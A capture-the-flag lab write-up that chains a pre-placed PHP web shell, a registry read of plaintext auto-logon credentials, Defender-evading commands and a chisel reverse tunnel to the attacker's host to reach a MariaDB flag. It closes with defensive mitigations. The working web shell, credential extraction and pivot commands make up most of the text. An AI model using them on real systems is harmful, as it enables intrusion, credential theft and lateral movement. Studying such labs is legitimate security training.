# HackSmarter — Staged

> A public XAMPP box hands you a web shell, a plaintext auto-logon password is sitting in the registry, and the MariaDB server you actually need lives on the far side of a network boundary. The lab is one long lesson in turning a foothold into *reach*.

| Field | Value |
|---|---|
| **Platform** | HackSmarter |
| **Difficulty** | Medium |
| **Web tier** | `web.hacksmarter` — Windows Server 2022, XAMPP (Apache 2.4.58 / PHP 8.0.30) |
| **DB tier** | `sqlsrv.hacksmarter` — Ubuntu 22.04, MariaDB 10.6.22 |
| **Entry point** | Pre-staged PHP web shell at `/hacksmarter/shell.php` |
| **Credential** | `p.richardson` : `^^CThacker66` (Winlogon auto-logon) |
| **Pivot** | chisel reverse port-forward `R:13306:sqlsrv.hacksmarter:3306` |
| **Flag** | `admin_api_token` in `hacksmarter_db.final_config` |

## Recon

The lab brief sets the scene: *another operator already exploited a file upload and left a web shell behind*. Our job starts at that shell — but it is worth understanding what it is sitting on, because that shapes every later decision.

Start by putting the hostnames in `/etc/hosts` (adjust to whatever IPs your lab hands you):

```bash
sudo tee -a /etc/hosts <<'EOF'
10.1.219.131  web.hacksmarter
10.1.73.73    sqlsrv.hacksmarter
10.0.16.241   DC01.hacksmarter.local
EOF
```

A quick service scan of the web tier:

```bash
nmap -sC -sV -p 80,443,3389,5985 web.hacksmarter
```

```
80/tcp   open  http       Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
443/tcp  open  ssl/http   Apache httpd 2.4.58 ((Win64) OpenSSL/3.1.3 PHP/8.0.30)
3389/tcp open  ms-wbt-server
5985/tcp open  http       Microsoft HTTPAPI httpd 2.0
```

So: Windows Server 2022, an XAMPP stack, RDP, and WinRM. The root of the site is the stock XAMPP dashboard, but the interesting application is a folder deeper:

```bash
curl -s http://web.hacksmarter/hacksmarter/
```

```html
<h1>File Upload</h1>
<form action="upload.php" method="post" enctype="multipart/form-data">
    <input type="file" name="fileToUpload" id="fileToUpload">
    <input type="submit" value="Upload File" name="submit">
</form>
```

![The File Upload application at /hacksmarter/](images/01-recon-web.png)

That is the whole app: a one-page upload demo. The directory listing behind it tells the rest of the story — `index.html` (328 bytes), `upload.php` (574 bytes), `shell.php` (30 bytes), and an `uploads/` folder.

### What the vulnerability actually is

`upload.php` is about as small as a file upload handler can be. It takes `$_FILES['fileToUpload']` and calls `move_uploaded_file()` into `uploads/` with no extension allowlist, no MIME check, and no content inspection. Because `uploads/` sits inside the web root and Apache is configured to execute `.php`, any file you upload is both stored and executed.

That is the vulnerability: **unrestricted file upload leading to remote code execution** as the Apache service account. The previous operator used it to drop a 30-byte shell:

```php
<?php system($_GET['cmd']); ?>
```

The lab leaves that `shell.php` in place as your starting foothold. Driving it is straightforward — `curl -G --data-urlencode` does the URL-encoding for you, which is much kinder than hand-encoding spaces, quotes, and backslashes:

```bash
curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' --data-urlencode 'cmd=whoami'
```

```
ec2amaz-ibnmck4\j.smith
```

![whoami through the web shell](images/02-webshell-rce.png)

We are `j.smith`, the account running XAMPP. No privilege escalation yet — but enough to read files and reach the network.

## Foothold: credentials out of Winlogon

Before reaching for the usual Windows toolbox, notice the constraint in the brief: **Windows Defender is enabled**. Mimikatz, GodPotato, PrintSpoofer, SharpUp, and SharpChrome are all signatured and will be quarantined the moment they touch disk. We do not need them here.

Auto-logon is configured on this host, and Windows stores those credentials in plaintext under the Winlogon registry key. A native PowerShell read is not a credential-dumping tool — there is nothing for Defender to signature:

```bash
PS=$(cat <<'EOF'
powershell -NoP -Command "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' | Select-Object DefaultUserName,DefaultPassword | Format-List"
EOF
)
curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' --data-urlencode "cmd=$PS"
```

```
DefaultUserName : p.richardson
DefaultPassword : ^^CThacker66
```

![Winlogon auto-logon credentials](images/03-winlogon-creds.png)

Two things are worth slowing down for.

**The Defender workaround.** This is the entire trick: use living-off-the-land commands instead of binaries Defender recognizes. A registry read via PowerShell is indistinguishable from administration; chisel (later) is a Go binary that does not carry a known-bad signature. The chain never needs Mimikatz, a potato, or a credential-dumping tool.

**The carets are real.** The stored password is `^^CThacker66` — both carets are part of it. `^CThacker66` and `CThacker66` both return `ERROR 1045 (28000): Access denied`. `^` is `cmd.exe`'s escape character, and the value survives several shell layers (PHP `system()` → `cmd.exe` → the MySQL client) before it reaches the database, so quote it carefully and keep both.

One red herring while you are in the web root: `type C:\xampp\passwords.txt` advertises the default XAMPP `root` account with no password. It does not work against this database — `root` is denied. The Winlogon credential is the one that matters.

## Lateral movement: why the tunnel has to be reverse

From Kali, the database is a mirage:

```bash
nmap -p 3306 sqlsrv.hacksmarter
```

```
3306/tcp filtered
```

ICMP reaches the host, but TCP 3306 does not. The two servers sit on different segments, and the database only accepts connections from the web tier. That kills the obvious idea of a local port-forward from Kali: Kali cannot route to `sqlsrv.hacksmarter` in the first place, so there is nothing to forward *to*. The Windows host is the only machine that can reach the database, which means the connection has to originate there.

That is exactly what a chisel **reverse** port-forward gives you:

- Kali runs `chisel server -p 8080 --reverse` and acts as the relay.
- The Windows client dials **out** to `Kali:8080` — egress the web tier allows.
- `R:13306:sqlsrv.hacksmarter:3306` asks the server to open `127.0.0.1:13306` on Kali and pipe every connection back down the client's outbound session to `sqlsrv.hacksmarter:3306`.

In chisel syntax, `R:` is a *remote* (server-side) listener, as opposed to `L:` which would try to listen on the client. The direction is the whole point: the listener lives on our side, but the dial happens on the target's side.

### Delivering and launching chisel

The upload form is the path of least resistance — no need to make the Windows host fetch a binary over a network it cannot route to. Grab the Windows build on Kali and push it through `upload.php`:

```bash
curl -sL -o chisel.zip \
  https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.zip
unzip -o chisel.zip chisel.exe

curl -s -F 'fileToUpload=@chisel.exe' http://web.hacksmarter/hacksmarter/upload.php
```

```
The file chisel.exe has been successfully uploaded.
```

It lands at `C:\xampp\htdocs\hacksmarter\uploads\chisel.exe`. Now start the relay on Kali (discover `tun0` dynamically — the IP changes between lab sessions):

```bash
LHOST=$(ip -4 addr show tun0 | awk '/inet /{print $2}' | cut -d/ -f1)
chisel server -p 8080 --reverse
```

Then launch the client through the web shell:

```bash
PS=$(cat <<EOF
powershell -NoP -Command "Start-Process 'C:\xampp\htdocs\hacksmarter\uploads\chisel.exe' -ArgumentList 'client','$LHOST:8080','R:13306:sqlsrv.hacksmarter:3306' -RedirectStandardOutput 'C:\xampp\htdocs\hacksmarter\uploads\cout.log' -RedirectStandardError 'C:\xampp\htdocs\hacksmarter\uploads\cerr.log' -WindowStyle Hidden"
EOF
)
curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' --data-urlencode "cmd=$PS"
```

Two practical notes. `Start-Process -WindowStyle Hidden` plus the redirects keeps the client off the console and leaves logs we can read through the shell. And the HTTP request may hang or time out while the shell waits on the spawned process — that is expected. Do not trust the HTTP response; verify the tunnel:

```bash
ss -tlnp | grep 13306
```

```
LISTEN 0 4096 *:13306 *:* users:(("chisel",pid=...,fd=...))
```

If it is not listening, read the client log through the shell:

```bash
curl -sG 'http://web.hacksmarter/hacksmarter/shell.php' \
  --data-urlencode 'cmd=type C:\xampp\htdocs\hacksmarter\uploads\cerr.log'
```

![Chisel reverse tunnel established](images/04-chisel-pivot.png)

If chisel is blocked in your environment, the same pivot is one Sliver `socks5 start` (plus proxychains) or a Ligolo-ng agent away — different plumbing, same idea: get the target to originate the connection.

## The database

With the tunnel up, `127.0.0.1:13306` on Kali is the MariaDB instance on `sqlsrv.hacksmarter`:

```bash
mysql --skip-ssl -h 127.0.0.1 -P 13306 -u p.richardson -p'^^CThacker66' \
  -e 'SELECT * FROM hacksmarter_db.final_config;'
```

```
+----+-----------------+------------------------------------------+
| id | key_name        | key_value                                |
+----+-----------------+------------------------------------------+
|  1 | admin_api_token | <ADMIN_API_TOKEN_REDACTED>               |
|  2 | system_status   | Operational                              |
+----+-----------------+------------------------------------------+
```

The `--skip-ssl` flag matters. The modern MySQL client negotiates TLS by default, and this MariaDB build does not offer it, so without the flag you get:

```
ERROR 2026 (HY000): TLS/SSL error: SSL is required, but the server does not support it
```

(On MySQL 8 clients the equivalent is `--ssl-mode=DISABLED`.)

![MariaDB final_config — flag redacted](images/05-mariadb-flag.png)

And that is the flag: `admin_api_token` = `<ADMIN_API_TOKEN_REDACTED>`.

## Defensive takeaways

| Weakness | Mitigation |
|---|---|
| Unrestricted upload (`upload.php` calls `move_uploaded_file()` with no checks) | Allowlist extensions, validate MIME and magic bytes, store uploads outside the web root, and disable `system()`/`exec()`/`shell_exec()` in `php.ini` |
| Plaintext Winlogon `DefaultPassword` | Avoid auto-logon where possible; use gMSA or LSA protection; audit the registry for clear-text credentials |
| Web tier can reach both the DB and the internet | Least-privilege service account for Apache; egress filtering (block outbound 8080); DB firewall restricted to application hosts |
| Unauthenticated chisel relay | Enable `--auth` and TLS on the chisel server; alert on long-lived outbound tunnels |
| Legacy MariaDB without TLS | Enable TLS on the DB; document client flags (`--skip-ssl`) for legacy builds |

## Automated solve

The repo also ships `boot2root.py`, an idempotent end-to-end solve: it discovers `tun0`, drives the web shell, harvests the Winlogon credentials, uploads and launches chisel, and reads the flag from `final_config`. Each stage writes its own evidence file — `out/step1_recon.txt`, `out/step2_creds.txt`, `out/step3_tunnel.txt`, `out/step4_flag.txt` — and a stage is skipped whenever its output already exists, so re-running after a partial solve never repeats completed work.

```bash
python3 boot2root.py
```

It is there if you want to watch the whole chain run in one shot, or to check your manual work. The manual path above is still the part worth learning — the script just automates the decisions you have already made.
